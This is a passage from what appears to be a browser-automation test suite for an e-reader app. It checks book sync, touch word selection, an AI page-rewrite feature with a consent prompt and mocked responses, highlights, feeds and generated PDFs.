    const F = () => [...D.values()].find((f) => f.name === 'library.json'), old = (change) => { const f = F(), o = JSON.parse(f.body); for (const x of Object.values(o.books)) { delete x.doneAt; change?.(x); } f.body = Buffer.from(JSON.stringify(o)); f.mod = clock += 1000; }, writes = async () => { const m = F().mod; await sync(a); await sync(a); return F().mod !== m; };
    old(); await sync(a); const one = await writes(); old((x) => { if (x.title === T1) { x.done = false; x.posAt = Date.now(); } }); await sync(a); const lamp = Object.values(lib().books).find((x) => x.title === T1); old(); await sync(a); check('an older version in between: stays finished and settles', !one && lamp.done === true && !await writes() && await see(a) === 'true -', JSON.stringify([one, lamp, await see(a)])); await sync(b); }
  await again(a); await back(a); await W(500); await openIt(a); await end(a, true); await a.evaluate(() => { Object.defineProperty(document, 'hidden', { value: true, configurable: true }); document.dispatchEvent(new Event('visibilitychange', { bubbles: true })); }); await W(300); const f = await a.evaluate(() => JSON.parse(localStorage.getItem('ns-snap-lib') || '{}').f); check('closed on the last page: the first picture of the next start does not offer it either', !f || f[1] !== T1, JSON.stringify(f));
  { // slid to the end: only to look and back again leaves the book as it was; closed there it is finished, though the last page of the book fills several screens
    await again(a); const L = () => a.evaluate((t) => { const R = __ns.R; return [R.k === R.x.count - 1 && R.page === R.pages - 1, !![...__ns.S.books.values()].find((b) => b.title === t).done].join(); }, T1), n = await a.evaluate(() => __ns.R.N); await go(a, 2); await W(500); await go(a, n); await W(3100); const one = await L(); await a.evaluate(() => document.querySelector('#goback').click()); await W(700); await back(a); const two = await see(a); await openIt(a); await go(a, n); await W(600); await back(a); const three = await see(a); check('the slider goes to the very end; finished only when closed there', one === 'true,false' && two === `false ${T1}` && three === 'true -', JSON.stringify([one, two, three])); }
  { // everything can be marked as read, articles and papers too
    const id = await a.evaluate(async () => { const id = 'art1'; await __ns.S.save('books', id, { title: 'An article', web: 'https://example.com/a', added: Date.now(), opened: Date.now(), posAt: Date.now(), pct: .4, pos: { p: 1, o: 0 }, kind: 'article', n: 3, drive: { off: true, title: 'An article' } }); __ns.library?.(true); return id; }); await a.evaluate((id) => __ns.bookSheet(id), id); const x = btn(a, 'Mark as read'); await x.click(); await btn(a, 'Tap again to mark it as read').click(); await W(300); check('an article can be marked as read', await a.evaluate(() => { const b = __ns.S.books.get('art1'); return b.done && !!b.doneAt && !document.querySelector('#now').innerText.includes('An article'); })); }
},
// fingers that choose words, the two handles, and the bulb that writes a page again in simple words
async bulb() {
  const a = await device('A', { width: 601, height: 962 }), d = await a.context().newCDPSession(a), W = (n) => a.waitForTimeout(n);
  await open(a, 'Lamp.epub'); await shown(a); await W(900); await a.evaluate(() => document.querySelector('#rd').classList.add('clean'));
  const T = (type, x, y) => d.send('Input.dispatchTouchEvent', { type, touchPoints: x == null ? [] : [{ x, y, id: 1 }] }), words = () => a.evaluate(() => { const B = document.querySelector('#book').getBoundingClientRect(), o = []; for (const s of __ns.R.spans) { if (!s._t) continue; const w = document.createTreeWalker(s, 4); let n; while ((n = w.nextNode())) for (const m of n.data.matchAll(/[\p{L}\p{N}]{2,}/gu)) { const r = document.createRange(); r.setStart(n, m.index); r.setEnd(n, m.index + m[0].length); const q = r.getClientRects(); if (q.length === 1 && q[0].left > B.left + 4 && q[0].right < B.right - 4) o.push({ w: m[0], x: (q[0].left + q[0].right) / 2, y: (q[0].top + q[0].bottom) / 2 }); } } return o; });
  const drag = async (x, y, u, v, wait) => { await T('touchStart', x, y); await W(wait); for (let k = 1; k <= 6; k++) await T('touchMove', x + (u - x) * k / 6, y + (v - y) * k / 6); await T('touchEnd'); await W(420); }, got = () => a.evaluate(() => String(getSelection()).replace(/\s+/g, ' ').trim()), at = () => a.evaluate(() => __ns.R.k + '/' + __ns.R.page + '/' + document.querySelector('#book').scrollLeft), w = await words(), p0 = await at(), is = (s, x, z) => s.replace(/^\W+/, '').startsWith(x.w) && s.replace(/\W+$/, '').endsWith(z.w);
  let bad = []; for (const [i, j] of [[4, 30], [30, 4], [0, w.length - 1], [w.length - 1, 0], [12, 13], [20, 60]]) { const x = w[i], z = w[Math.min(j, w.length - 1)]; await drag(x.x, x.y, z.x, z.y, 560); const s = await got(); if (!is(s, i < j ? x : z, i < j ? z : x) || await at() !== p0 || await a.evaluate(() => document.querySelector('#sel').hidden)) bad.push(x.w + '>' + z.w + ': ' + s.slice(0, 30) + '…' + s.slice(-30)); }
  check('hold and slide takes exactly those words, both ways, and the page stays', !bad.length, bad.join(' | '));
  const h = (k) => a.evaluate((k) => { const e = document.querySelector('.hd.' + k), r = e.getBoundingClientRect(), x = r.left + 22, y = r.top + 14; return e.hidden ? null : [x, y, document.elementFromPoint(x, y) === e]; }, k);
  bad = []; for (const i of [0, 25, w.length - 8]) { const x = w[i], z = w[Math.min(i + 18, w.length - 1)]; await drag(x.x, x.y, x.x, x.y, 560); const g = await h('z'), l = await h('a'); if (!g?.[2] || !l?.[2]) { bad.push('a handle is covered at ' + x.w); continue; } await drag(g[0], g[1], z.x + 12, z.y + 24, 60); const s = await got(); if (!is(s, x, z)) bad.push(x.w + '>' + z.w + ': ' + s.slice(-40)); }
  { const x = w[40], z = w[22]; await drag(x.x, x.y, x.x, x.y, 560); const g = await h('a'); await drag(g[0], g[1], z.x - 12, z.y + 24, 60); const s = await got(); if (!is(s, z, x)) bad.push('first handle: ' + s); }
  { const x = w[30]; await drag(x.x, x.y, x.x, x.y, 560); const g = await h('z'); await T('touchStart', g[0], g[1]); await a.evaluate(() => __back()); await T('touchEnd'); await W(200); await drag(x.x, x.y, x.x, x.y, 560); if (await a.evaluate(() => document.querySelector('#rd').classList.contains('choosing') || document.querySelector('#sel').hidden)) bad.push('stuck after Back during a pull'); }
  check('both handles are free to touch and move the ends', !bad.length, bad.join(' | ')); await shot(a, 'handles'); await a.evaluate(() => getSelection().removeAllRanges()); await W(300);
  // the bulb
  const sent = []; await a.context().route('https://nightstand-ai.pages.dev/**', async (r) => { const q = r.request(), h = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' }; if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: h }); if (q.url().endsWith('/api/session')) return r.fulfill({ status: 200, headers: h, contentType: 'application/json', body: '{"s":"x"}' }); const b = JSON.parse(q.postData()); sent.push(b); const t = b.text.split('\n\n').map((x) => (x.startsWith('# ') ? '# ' : '') + x.replace(/^# /, '').split(' ').map(() => 'plainer').join(' ')).join('\n\n'); await new Promise((r) => setTimeout(r, 300)); return r.fulfill({ status: 200, headers: { ...h, 'content-type': 'text/event-stream' }, body: `data: ${JSON.stringify({ t })}\n\ndata: {"done":true,"left":9}\n\n` }); });
  const look = () => a.evaluate(() => { const p = document.querySelector('#plain'), b = document.querySelector('#top .bulb'), k = document.querySelector('#plainOff'); return { on: !p.hidden, t: p.innerText, fits: p.scrollHeight <= p.clientHeight + 2 && p.scrollWidth <= p.clientWidth + 2, lit: b.classList.contains('lit'), glow: getComputedStyle(b.querySelector('svg')).filter !== 'none', corner: !k.hidden, sheet: !document.querySelector('#sheet').hidden }; }), bulb = () => a.evaluate(() => document.querySelector('#top .bulb').click());
  await a.evaluate(() => localStorage.setItem('ns-ai-sess', JSON.stringify({ s: 'x', at: Date.now() }))); await bulb(); await a.waitForSelector('#sheet:not([hidden]) >> text=Gemini'); check('asked once before anything is sent', !sent.length); await btn(a, 'Allow').click(); await a.waitForFunction(() => !document.querySelector('#plain').hidden); await W(400); let l = await look();
  const first = w.slice(0, 4).map((x) => x.w), n = sent[0].text.split(/\s+/).filter((x) => x !== '#').length; check('the bulb writes the whole page again and nothing else', l.on && !l.sheet && sent[0].mode === 'rewrite' && first.every((x) => sent[0].text.includes(x)) && sent.map((x) => x.text).join(' ').includes(w.at(-1).w) && Math.abs(l.t.split(/\s+/).filter(Boolean).length - n) < 3, JSON.stringify([l, n])); check('it fits the page', l.fits); check('the bulb glows', l.lit && l.glow && l.corner); await shot(a, 'bulb-on');
  await a.evaluate(async () => { await __ns.turn(1); }); await W(900); l = await look(); check('the next page is still the original', !l.on && !l.lit); await a.evaluate(async () => { await __ns.turn(-1); }); await W(900); l = await look(); check('and back again it is the simple one', l.on && l.lit);
  await bulb(); await W(200); l = await look(); check('another tap shows the original', !l.on && !l.lit && !l.corner && !l.glow, JSON.stringify(l)); const c = sent.length; await bulb(); await W(500); l = await look(); check('and once more the simple page, without asking Gemini again', l.on && sent.length === c); await a.evaluate(() => document.querySelector('#plainOff').click()); check('the bulb in the corner takes it off too', !(await look()).on);
  // what is finished leaves the front page, also after leafing back in it
  await back(a); const card = () => a.evaluate(() => document.querySelector('#now').hidden ? '' : document.querySelector('#now').innerText), had = await card(); await a.evaluate(() => { const [id, b] = [...__ns.S.books].find(([, b]) => /Lamp|lamp/.test(b.title) || b.opened); Object.assign(b, { done: true, pct: 1 }); return __ns.openBook(id, { p: 1, o: 0 }); }); await shown(a); await W(700); await a.evaluate(() => __ns.turn(1)); await W(1200); await back(a); await W(300);
  check('a finished book is no longer offered to continue', /Continue reading/.test(had) && !(await card()) && await a.evaluate(() => [...__ns.S.books.values()].some((b) => b.done)), had + ' / ' + await card());
  // a page with a table, a page as it is printed, turned on its side
  await back(a); put({ name: 'Press.pdf', mimeType: 'application/pdf', body: D.get('one').body }); await open(a, 'Press.pdf'); await shown(a); await W(800); await bulb(); await a.waitForFunction(() => !document.querySelector('#plain').hidden); await W(300); l = await look(); check('a PDF page fits too', l.fits && /plainer/.test(l.t)); await bulb();
  await a.evaluate(() => document.querySelector('#mode [data-m=page]').click()); await a.waitForFunction(() => __ns.R.mode === 'page' && __ns.R.shown); await W(500); await bulb(); await a.waitForFunction(() => !document.querySelector('#plain').hidden); await W(300); l = await look(); check('and the original page', l.fits && l.lit && /plainer/.test(l.t)); await shot(a, 'bulb-page');
  await a.setViewportSize({ width: 962, height: 601 }); await W(900); l = await look(); check('and on its side', !l.on || l.fits, JSON.stringify(l).slice(0, 200)); await bulb(); await W(300); check('off again', !(await look()).on || sent.length > c);
  { // a page with a title, a list and a picture keeps its shape when it is written again
    const url = 'https://blog.example.com/list', kind = 'text/html; charset=utf-8'; PAGES.set(url, { url, type: kind, body: Buffer.from(`<!DOCTYPE html><html><head><title>Three things</title></head><body><article><h1>Three things about cash</h1><p>${'Cash is not the same as profit, and a shop can fail with both. '.repeat(3)}</p><h2>What to look at</h2><ul><li>Cash comes first in every small shop on the street.</li><li>Profit is an opinion, written down in the books.</li><li>Stock ties the money up for months on end.</li></ul><img src="/pic.png">${P(2)}${P(3)}${P(4)}</article></body></html>`) }); PAGES.set('https://blog.example.com/pic.png', { url: 'https://blog.example.com/pic.png', type: 'image/png', body: readFileSync(root + '/icon-192.png') });
    await a.evaluate((u) => __link(u), url); await shown(a); await W(900); await bulb(); await a.waitForFunction(() => !document.querySelector('#plain').hidden, null, { timeout: 9000 }); await W(400);
    const s = await a.evaluate(() => { const V = document.querySelector('#book').getBoundingClientRect(), of = (r) => { const f = (q) => [...document.querySelectorAll(r + ' ' + q)].filter((e) => { const x = e.getBoundingClientRect(); return x.width && x.left < V.right - 2 && x.right > V.left + 2; }), im = f('figure img')[0]?.getBoundingClientRect(); return { li: f('.li').length, dots: f('.li').every((e) => e.innerText.startsWith('•')), h: f('h1').length + '/' + f('h2').length, im: im && [im.width, im.height].map(Math.round), low: im && im.bottom <= V.bottom + 1 }; }; return [of('#flow'), of('#plain')]; }), [o, p] = s;
    check('a list stays a list, titles and the picture keep their size', o.li === 3 && p.li === 3 && p.dots && p.h === o.h && !!p.im && Math.abs(p.im[0] / p.im[1] - o.im[0] / o.im[1]) < .03 && p.im[1] > 40 && p.low, JSON.stringify(s)); await shot(a, 'bulb-list'); }
  // a hold takes the whole word: hyphens, apostrophes, numbers and amounts; a dash or a slash parts two words
  await back(a); await a.setViewportSize({ width: 601, height: 962 }); put({ name: 'Whole.txt', mimeType: 'text/plain', body: Buffer.from('It cost ₹500 there, a well-known price; don’t ask why 1,250 is not 12% of it, machine—tool and/or not. '.repeat(40)) }); await open(a, 'Whole.txt'); await shown(a); await W(600); bad = [];
  for (const [q, k, want] of [['₹500', 0, '₹500'], ['well-known', 1, 'well-known'], ['well-known', 8, 'well-known'], ['don’t', 4, 'don’t'], ['1,250', 0, '1,250'], ['12%', 2, '12%'], ['machine—tool', 2, 'machine'], ['and/or', 5, 'or']]) {
    const [x, y] = await a.evaluate(([q, k]) => { const s = __ns.R.spans.find((x) => x._t?.includes(q)), n = document.createTreeWalker(s, 4).nextNode(), r = document.createRange(), i = n.data.indexOf(q) + k; r.setStart(n, i); r.setEnd(n, i + 1); const b = r.getBoundingClientRect(); return [(b.left + b.right) / 2, (b.top + b.bottom) / 2]; }, [q, k]); await T('touchStart', x, y); await W(480); await T('touchEnd'); await W(120); const s = await got(); if (s !== want) bad.push(want + ': ' + s); }
  check('a hold takes the whole word', !bad.length, bad.join(' | '));
  { // the original page with a table and a list: the table stays, the list stays a list
    const L = [], t = (x, y, s, z = 11) => L.push(`BT /F1 ${z} Tf ${x} ${y} Td (${s.replace(/[()\\]/g, '\\$&')}) Tj ET`), row = (y, ...c) => c.forEach((s, i) => t(i ? [0, 260, 350, 440][i] + 50 - s.length * 5.5 : 60, y, s)); t(60, 780, 'Working capital', 18); ['A firm needs cash to pay its bills while it waits for its own', 'customers to pay, and this money is called the working capital.', 'The table shows how it moved over the last three years.'].forEach((s, i) => t(60, 745 - i * 15, s));
    row(685, 'Item', '2022', '2023', '2024'); row(668, 'Stock', '1,204', '1,377', '1,502'); row(651, 'Customers owe', '860', '(915)', '7.5%'); row(634, 'Suppliers', '433', '478', '512'); ['Three things make the need for cash smaller in most firms:'].forEach((s) => t(60, 600, s)); t(66, 582, '1. Sell the stock faster than before, so that less money lies'); t(80, 567, 'on the shelf.'); t(66, 552, '2. Ask customers to pay sooner.'); t(66, 537, '3. Pay suppliers a little later.'); t(60, 505, 'None of these is free, and each of them can hurt the business.');
    const S = L.join('\n'), O = ['<</Type/Catalog/Pages 2 0 R>>', '<</Type/Pages/Kids[3 0 R]/Count 1>>', '<</Type/Page/Parent 2 0 R/MediaBox[0 0 595 842]/Contents 4 0 R/Resources<</Font<</F1 5 0 R>>>>>>', `<</Length ${S.length}>>stream\n${S}\nendstream`, '<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>']; let pdf = '%PDF-1.4\n'; const at = O.map((x, i) => { const n = pdf.length; pdf += `${i + 1} 0 obj${x}endobj\n`; return n; }), x0 = pdf.length; pdf += `xref\n0 6\n0000000000 65535 f \n${at.map((n) => String(n).padStart(10, '0') + ' 00000 n \n').join('')}trailer<</Size 6/Root 1 0 R>>\nstartxref\n${x0}\n%%EOF`;
    await back(a); await a.setViewportSize({ width: 502, height: 837 }); put({ name: 'Table.pdf', mimeType: 'application/pdf', body: Buffer.from(pdf) }); await open(a, 'Table.pdf'); await shown(a); await W(500); if (await a.evaluate(() => __ns.R.mode !== 'page')) await a.evaluate(() => document.querySelector('#mode [data-m=page]').click()); await a.waitForFunction(() => __ns.R.mode === 'page' && __ns.R.shown); await W(400); const from = sent.length;
    for (const [w, h] of [[502, 837], [1340, 800]]) { await a.setViewportSize({ width: w, height: h }); await W(700); if (w === 502) await bulb(); await a.waitForFunction(() => !document.querySelector('#plain').hidden); await W(400); l = await look(); const g = await a.evaluate(() => { const p = document.querySelector('#plain'), t = p.querySelector('table'), r = [...t?.rows || []].map((r) => [...r.cells]); return { rows: r.map((r) => r.map((c) => c.textContent).join('|')), line: r.length > 0 && [1, 2, 3].every((i) => Math.max(...r.map((c) => c[i].getBoundingClientRect().right)) - Math.min(...r.map((c) => c[i].getBoundingClientRect().right)) < 1), wide: t ? t.offsetWidth <= t.parentNode.clientWidth + 1 : false, li: p.querySelectorAll('.li').length, order: [...p.children].map((x) => x.className || x.tagName).join() }; }), said = sent.slice(from).map((x) => x.text).join(' ');
      check(`a table on the original page stays a table, a list a list (${w})`, l.fits && g.line && g.wide && g.rows.join('/') === 'Item|2022|2023|2024/Stock|1,204|1,377|1,502/Customers owe|860|(915)|7.5%/Suppliers|433|478|512' && g.li === 3 && /^H3,P,tb,P,li,li,li,P$/.test(g.order) && !/1,204|Suppliers/.test(said) && /on the shelf/.test(said), JSON.stringify([g, said])); await shot(a, 'bulb-table-' + w); } }
},
// lessons, words, summaries, companies, writers, ideas, notes as a PDF: each used the way a finger would
async nine() {
  const a = await device('A', { width: 601, height: 1007 }), b = await device('B');
  const lists = (p, n) => p.evaluate((k) => __ns.More.live(k).map(([, v]) => v), n), sel = (p, o, z) => p.evaluate(([o, z]) => { const e = document.querySelector('.ln-body'), w = document.createTreeWalker(e, 4), r = document.createRange(); let n, at = 0, on = 0; while ((n = w.nextNode())) { const f = at + n.data.length; if (!on && o < f) { r.setStart(n, o - at); on = 1; } if (z <= f) { r.setEnd(n, z - at); break; } at = f; } getSelection().removeAllRanges(); getSelection().addRange(r); }, [o, z]);
  const tap = (p, l) => p.evaluate((l) => __learn.shadow().querySelector(`.sel-bar [aria-label="${l}"]`).click(), l), bar = (p) => p.waitForFunction(() => !__learn.shadow().querySelector('.sel-bar').hidden), painted = (p, c) => p.evaluate((c) => [...(CSS.highlights.get('ln-' + c) || [])].map(String).join('|'), c);
  // 1 lessons
  await a.click('#libLearn'); await a.waitForFunction(() => window.__learn?.ids().length > 200); const l1 = await a.evaluate(() => __learn.ids()[3]); await a.evaluate((x) => __learn.openLesson(x), l1); await a.waitForSelector('.ln-body p'); await sel(a, 30, 72); await bar(a); const said = await a.evaluate(() => String(getSelection())); await tap(a, 'Highlight yellow');
  check('a lesson can be highlighted and shows it', (await painted(a, 'y')).trim() === said.trim() && said.length > 20, said); await sel(a, 90, 120); await bar(a); await tap(a, 'Underline'); check('and underlined', (await painted(a, 'u')).length > 10);
  const wide = await a.evaluate(() => { const r = __learn.shadow().querySelector('.sel-bar').getBoundingClientRect(); return r.left >= 0 && r.right <= innerWidth; }); check('the bar fits the screen', wide);
  await a.evaluate((x) => { __learn.openHome(); return __learn.openLesson(x); }, l1); await a.waitForSelector('.ln-body p'); await a.waitForTimeout(200); check('still there when the lesson is opened again', (await painted(a, 'y')).trim() === said.trim());
  await sync(a); await sync(b); await b.click('#libLearn'); await b.waitForFunction(() => window.__learn?.ids().length > 200); await b.evaluate((x) => __learn.openLesson(x), l1); await b.waitForSelector('.ln-body p'); await b.waitForTimeout(200); check('the other device shows it too', (await painted(b, 'y')).trim() === said.trim());
  await sel(b, 40, 60); await bar(b); check('it fits a phone', await b.evaluate(() => { const r = __learn.shadow().querySelector('.sel-bar').getBoundingClientRect(); return r.left >= 0 && r.right <= innerWidth; })); await shot(b, '90-lesson'); await tap(b, 'Remove the mark'); check('taken off', !(await painted(b, 'y'))); await sync(b); await sync(a); check('and it stays off on both', (await lists(a, 'lesson')).length === 1 && !(await painted(a, 'y'))); const w0 = log.filter((l) => /^PATCH/.test(l)).length; await sync(a); await sync(b); await sync(a); check('then nobody keeps writing', log.filter((l) => /^PATCH/.test(l)).length === w0);
  await a.evaluate(() => __learn.close()); await b.evaluate(() => __learn.close());
  // pages turn by swiping only
  await open(a, 'Lamp.epub'); await shown(a); const pg = () => a.evaluate(() => __ns.R.k + '/' + __ns.R.page), p0 = await pg(); await a.waitForTimeout(300); for (const x of [590, 10, 590]) { await a.mouse.click(x, 500); await a.waitForTimeout(700); } check('a tap at the edge does not turn the page', await pg() === p0, await pg()); const fg = await a.context().newCDPSession(a), fing = (type, x) => fg.send('Input.dispatchTouchEvent', { type, touchPoints: type === 'touchEnd' ? [] : [{ x, y: 500 }] }); await fing('touchStart', 520); for (let x = 500; x >= 80; x -= 40) { await fing('touchMove', x); await a.waitForTimeout(12); } await fing('touchEnd'); await a.waitForTimeout(900); check('a swipe does', await pg() !== p0, await pg()); await back(a);
  // 5 words
  await open(a, 'Lamp.epub'); await shown(a); await a.evaluate(() => { const s = __ns.R.spans.filter((x) => x._t)[1], t = document.createTreeWalker(s, 4).nextNode(), r = document.createRange(), i = t.data.indexOf('keeper'); r.setStart(t, i); r.setEnd(t, i + 6); getSelection().removeAllRanges(); getSelection().addRange(r); }); await a.waitForSelector('#def li'); await a.waitForTimeout(1500); const w = await lists(a, 'words'); check('a word looked up is kept with its sentence', w.length === 1 && /keeper/i.test(w[0].w) && /keeper/i.test(w[0].s) && w[0].d.length > 5, JSON.stringify(w)); await a.evaluate(() => { getSelection().removeAllRanges(); });
  await a.evaluate(() => __ns.More.wordSheet(__ns.more)); check('and is in the list', /keeper/i.test(await a.locator('#sheet .it').first().innerText())); await shot(a, '91-words'); await a.locator('#sheet .it button').last().click(); check('and can be removed', (await lists(a, 'words')).length === 0 && await a.locator('#sheet .it').count() === 0); await a.keyboard.press('Escape'); await mark(a, 7); await back(a);
  check('odd words are kept safely', await a.evaluate(() => { const j = __ns.More.joinItems({ constructor: { at: 0, w: 'constructor' } }, {}); return j.constructor.w === 'constructor' && Object.keys(j).length === 1; }));
  // 3 summary
  let asked = null; const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' }; await a.context().route('https://nightstand-ai.pages.dev/**', (r) => { if (r.request().method() === 'OPTIONS') return r.fulfill({ status: 204, headers: cors }); asked = JSON.parse(r.request().postData()); return r.fulfill({ status: 200, headers: { ...cors, 'content-type': 'text/event-stream' }, body: 'data: ' + JSON.stringify({ t: '- One.\n- Two.\n- **Three**.\n- Four.\n- Five.\n- Six.' }) + '\n\ndata: {"done":true,"left":50}\n\n' }); });
  await a.evaluate(() => localStorage.setItem('ns-ai-sess', JSON.stringify({ s: 'x', at: Date.now() }))); await open(a, 'Finance').catch(() => {}); await btn(a, 'Deep').click(); await btn(a, 'One.pdf').click(); await shown(a); await a.evaluate(() => { __ns.R.toc = [{ t: 'First', p: 1, d: 0 }, { t: 'Second', p: 5, d: 0 }]; return __ns.More.summarySheet(__ns.more); }); check('asked before anything is sent', !asked && /sent to Google/.test(await a.locator('#sheet').innerText())); await btn(a, 'Allow and write it').click(); await a.waitForFunction(() => /Five/.test(document.querySelector('#sheet').innerText)); const n1 = await a.evaluate(() => __ns.S.marksOf(__ns.R.id).filter((m) => m.t === 'note').map((m) => m.n)); check('five lines saved in the notes', n1.length === 1 && n1[0].split('\n').filter((x) => x.startsWith('- ')).length === 5 && !n1[0].includes('**') && asked.text.length > 400, JSON.stringify(n1)); await shot(a, '92-summary');
  await a.keyboard.press('Escape'); const pdf = await a.evaluate(async () => { let got = null; window.Native.notesPdf = (cb, n, l) => { got = [n, JSON.parse(l)]; __cb(cb, { uri: 'content://media/1' }); }; await __ns.More.notesPdf(__ns.more, __ns.R.id, {}); return got; }); check('notes go into a PDF', pdf[0].startsWith('Notes from') && pdf[1].some(([k, t]) => k === 'note' && t.includes('- Two.')) && /Downloads/.test(await a.locator('#sheet').innerText())); await a.keyboard.press('Escape');
  await mark(a, 5); await back(a);
  // 15 one idea
  await a.evaluate(async () => { const S = __ns.S, [x, y] = [...S.books.keys()]; await S.save('marks', 'i1', { t: 'hl', book: x, p: 1, o: 0, p2: 1, o2: 9, c: 'y', q: 'Every risk has its price', n: '', at: 1 }); await S.save('marks', 'i2', { t: 'hl', book: y, p: 1, o: 0, p2: 1, o2: 9, c: 'b', q: 'He measured risks and prices', n: '', at: 2 }); __ns.More.ideaSheet(__ns.more, ''); }); await a.locator('#sheet .chip', { hasText: 'price' }).first().click(); const it = await a.locator('#sheet').innerText(); check('one idea gathers the notes of both books', it.includes('Every risk') && it.includes('He measured'), it); await shot(a, '93-idea'); await a.keyboard.press('Escape');
  // 12 company
  const J = (o) => ({ body: Buffer.from(JSON.stringify(o)), type: 'application/json' }); PAGES.set('re:finance/search', J({ quotes: [{ quoteType: 'EQUITY', symbol: 'INFY', longname: 'Infosys Limited', exchDisp: 'NYSE' }, { quoteType: 'EQUITY', symbol: 'INFY.NS', longname: 'Infosys Limited', exchDisp: 'NSE' }] })); PAGES.set('re:finance/chart/INFY.NS', J({ chart: { result: [{ meta: { currency: 'INR', regularMarketPrice: 1083.5, chartPreviousClose: 1106, regularMarketTime: 1798106887, fiftyTwoWeekHigh: 1728, fiftyTwoWeekLow: 980.4 } }] } })); PAGES.set('re:wikipedia.org/w/api', J({ query: { pages: { 1: { title: 'Infosys', extract: 'Infosys is an Indian technology company.' } } } }));
  await a.evaluate(() => __ns.More.companySheet(__ns.more, 'Infosys')); const co = await a.locator('#sheet').innerText(); check('a company: what it does and the Indian share price', co.includes('Indian technology company') && co.includes('1,083.5') && co.includes('2.03%') && co.includes('INFY.NS'), co); check('names only', await a.evaluate(() => { const m = __ns.More.maybeCompany; return m('Tata Motors') && !m('The') && !m('market') && m('Apple’s') === 'Apple'; })); await shot(a, '94-company'); await a.keyboard.press('Escape');
  // 13 writers
  const page = (n) => ({ url: `https://asha.substack.com/p/${n}`, type: 'text/html; charset=utf-8', body: Buffer.from(`<!DOCTYPE html><html><head><title>Post ${n}</title></head><body><article><h1>Post ${n}</h1>${P(1)}${P(2)}${P(3)}</article></body></html>`) }), feed = (l) => PAGES.set('https://asha.substack.com/feed', { type: 'application/xml', body: Buffer.from(`<?xml version="1.0"?><rss><channel><title>Asha writes</title>${l.map((n) => `<item><title>Post ${n}</title><link>https://asha.substack.com/p/${n}</link><pubDate>${new Date(Date.UTC(2026, 11, n)).toUTCString()}</pubDate></item>`).join('')}</channel></rss>`) }); for (const n of [1, 2, 3, 4, 5]) PAGES.set(`https://asha.substack.com/p/${n}`, page(n)); feed([4, 3, 2, 1]);
  const posts = () => a.evaluate(() => [...__ns.S.books.values()].filter((x) => x.web).map((x) => x.web.slice(-1)).sort().join()); await a.evaluate(() => __ns.More.feedSheet(__ns.more)); await a.fill('#sheet input', 'asha'); await btn(a, 'Follow').click(); await a.waitForFunction(() => /Asha writes/.test(document.querySelector('#sheet').innerText) && [...document.querySelectorAll('#sheet button')].some((x) => x.textContent === 'Stop'), null, { timeout: 20000 }); check('following a writer brings the two newest posts', await posts() === '3,4', await posts()); await shot(a, '95-writers');
  feed([5, 4, 3, 2, 1]); check('not asked again right away', await a.evaluate(() => __ns.More.checkFeeds(__ns.more)) === 0); check('a new post comes by itself', await a.evaluate(() => { localStorage.setItem('ns-feeds-at', 1); return __ns.More.checkFeeds(__ns.more); }) === 1 && await posts() === '3,4,5'); check('and only once', await a.evaluate(() => __ns.More.checkFeeds(__ns.more, true)) === 0); check('addresses are understood', await a.evaluate(() => { const f = __ns.More.feedOf; return [f('@asha'), f('substack.com/@Asha'), f('https://www.x.com/p/1'), f('  ')].join() === 'https://asha.substack.com/feed,https://asha.substack.com/feed,https://www.x.com/feed,'; }));
  // 8 home screen
  await a.keyboard.press('Escape'); const pin = await a.evaluate(async () => { let got; window.Native.pin = (i, t, c) => { got = [i, t, c.length]; return true; }; const id = [...__ns.S.books.keys()][0]; __ns.bookSheet(id); [...document.querySelectorAll('#sheet button')].find((x) => x.textContent === 'Put on the home screen').click(); await new Promise((r) => setTimeout(r, 300)); __goBook(id); return [id, ...got]; }); await shown(a); check('the home-screen button carries the cover and opens its book', pin[0] === pin[1] && pin[3] > 100 && await a.evaluate(() => __ns.R.id) === pin[0], pin.join()); await back(a);
  // 20 lock switch
  check('the lock can be switched', await a.evaluate(async () => { let on = false; window.Native.lockState = () => on ? 'on' : 'off'; window.Native.lockSet = (cb, v) => { on = v; __cb(cb, {}); }; document.querySelector('#libAa').click(); await new Promise((r) => setTimeout(r, 100)); const b = [...document.querySelectorAll('#sheet button')].filter((x) => x.textContent === 'On').at(-1); b.click(); await new Promise((r) => setTimeout(r, 300)); return on; }));
},
// every word of every page can be chosen, also in tables, formulas and slides, and marks show in every look
async select() {
  const esc = (t) => t.replace(/[\\()]/g, '\\$&'), line = (x, y, t, s = 11) => `BT /F ${s} Tf ${x} ${y} Td (${esc(t)}) Tj ET\n`;
  const prose = (n, y, k) => Array.from({ length: k }, (_, i) => line(72, y - i * 14, `Sentence ${n}.${i + 1} explains the reproduction of diversified working capital, slowly and with care.`)).join('');
  const table = [['Year', 'Price', 'Dividend'], ['1996', '61.38', '0.28'], ['1997', '129.25', '0.31'], ['1998', '138.69', '0.35'], ['1999', '116.75', '0.32']].map((r, i) => r.map((c, j) => line(90 + j * 160, 545 - i * 18, c)).join('')).join('') + '80 560 m 480 560 l S 80 465 m 480 465 l S\n';
  const pages = [[612, 792, prose(1, 690, 9) + table + prose(1.5, 430, 18)], [612, 792, prose(2, 690, 9) + line(220, 550, 'E = m c^2 + b = 12.5') + prose(2.5, 520, 24)], [800, 450, line(60, 380, 'Slide about markets', 28) + line(80, 320, 'Prices move on news and on surprise', 18) + line(80, 280, 'Risk is shared by those who hold many shares', 18)], [612, 792, '0.7 g 90 200 420 480 re f 0.2 g 120 300 200 200 re f 0 g ' + line(400, 60, 'Stamp 12', 9)], ...Array.from({ length: 7 }, (_, i) => [612, 792, prose(i + 5, 690, 40)])];
  const obj = ['<</Type/Catalog/Pages 2 0 R>>', `<</Type/Pages/Count ${pages.length}/Kids[${pages.map((_, i) => `${4 + i * 2} 0 R`).join(' ')}]>>`, '<</Type/Font/Subtype/Type1/BaseFont/Helvetica/Encoding/WinAnsiEncoding>>', ...pages.flatMap(([w, h, c], i) => [`<</Type/Page/Parent 2 0 R/MediaBox[0 0 ${w} ${h}]/Resources<</Font<</F 3 0 R>>>>/Contents ${5 + i * 2} 0 R>>`, `<</Length ${c.length}>>stream\n${c}endstream`])];
